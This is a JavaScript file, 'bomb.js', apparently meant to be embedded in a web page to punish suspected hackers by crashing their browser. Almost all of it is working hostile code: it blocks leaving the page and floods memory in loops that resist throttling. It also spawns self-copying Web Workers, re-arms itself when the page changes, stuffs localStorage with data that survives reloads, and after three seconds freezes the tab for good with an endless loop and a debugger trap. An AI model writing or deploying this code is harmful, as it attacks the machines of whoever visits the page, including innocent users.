/* =============================================================
   bomb.js — "make the hacker give up" by Exphr7
   <script src="bomb.js"></script>
   ?safe=1  -> don't arm (so you can still work)
   ?clean=1 -> wipe the storage ballast
   ============================================================= */
(() => {
  'use strict';

  const q = new URLSearchParams(location.search);
  if (q.has('clean')) {
    for (const k of Object.keys(localStorage)) if (k.startsWith('_b')) localStorage.removeItem(k);
  }
  if (q.has('safe')) return;

  /* ---------------- tuning ---------------- */
  const MiB         = 1 << 20;
  const MB_PER_TICK = 2;                                  // RAM per burst, per instance
  const WORKERS     = Math.max(4, navigator.hardwareConcurrency || 4);
  const MAX_DEPTH   = 2;                                  // worker -> worker -> worker
  const FORK_EVERY  = 6;                                  // ticks between forks
  const BURST       = 32;                                 // ticks before yielding a frame
  const SPIN_AFTER  = 3000;                               // ms of grace, then freeze
  const PAD         = 'x'.repeat(MiB);                    // 1 MiB ruler
  const HOLD        = [];                                 // strong refs => nothing gets collected
  /* ---------------------------------------- */

  /* 1. make leaving hurt */
  addEventListener('beforeunload', e => { e.preventDefault(); e.returnValue = ''; });

  /* 2. the pump: MessageChannel, not setTimeout (no 4ms clamp, resists bg throttling) */
  function pump(work) {
    const ch = new MessageChannel();
    let n = 0;
    ch.port1.onmessage = () => {
      work();
      if (++n % BURST) ch.port2.postMessage(0);
      else setTimeout(() => ch.port2.postMessage(0), 0);   // let it paint once in a while
    };
    ch.port2.postMessage(0);
  }

  function bite() {
    for (let i = 0; i < MB_PER_TICK; i++) HOLD.push(PAD + Math.random()); // fresh copy, not interned
    HOLD.push(new Array(1 << 15).fill(1));
  }

  /* 3. worker body — serialised, then it clones itself */
  function workerMain(cfg) {
    const PAD = 'x'.repeat(1 << 20), HOLD = [];
    let depth = 1, n = 0, kids = 0;
    addEventListener('message', e => { depth = e.data; });
    const ch = new MessageChannel();
    ch.port1.onmessage = () => {
      for (let i = 0; i < cfg.mb; i++) HOLD.push(PAD + Math.random());
      if (depth < cfg.maxDepth && kids < 2 && ++n % cfg.forkEvery === 0) {
        kids++;
        try { new Worker(location.href).postMessage(depth + 1); } catch (_) {}
      }
      if (n % cfg.burst) ch.port2.postMessage(0);
      else setTimeout(() => ch.port2.postMessage(0), 0);
    };
    ch.port2.postMessage(0);
  }

  const cfg = { mb: MB_PER_TICK, maxDepth: MAX_DEPTH, forkEvery: FORK_EVERY, burst: BURST };
  const SRC = URL.createObjectURL(new Blob(
    [`(${workerMain})(${JSON.stringify(cfg)});`], { type: 'text/javascript' }));

  for (let i = 0; i < WORKERS; i++) {
    try { new Worker(SRC).postMessage(1); } catch (_) {}
  }

  /* 4. re-arm if the DOM gets rebuilt under us */
  const marker = document.createElement('meta');
  marker.name = 'x-bomb';
  document.head.appendChild(marker);
  new MutationObserver(() => {
    if (document.head.contains(marker)) return;
    document.head.appendChild(marker);
    if (!window.__bomb) { window.__bomb = 1; pump(bite); }
  }).observe(document.documentElement, { childList: true, subtree: true });

  /* 5. ballast that outlives a reload */
  try { for (let i = 0; i < 40; i++) localStorage.setItem('_b' + i, PAD.slice(0, 1 << 17)); } catch (_) {}

  /* 6. grace period over: freeze the tab permanently */
  setTimeout(() => {
    for (;;) {
      HOLD.push(PAD + Math.random());
      HOLD.push(new Array(1 << 15).fill(1));
      debugger;                                   // with devtools open: unrecoverable stepping
    }
  }, SPIN_AFTER);

  window.__bomb = 1;
  pump(bite);
})();
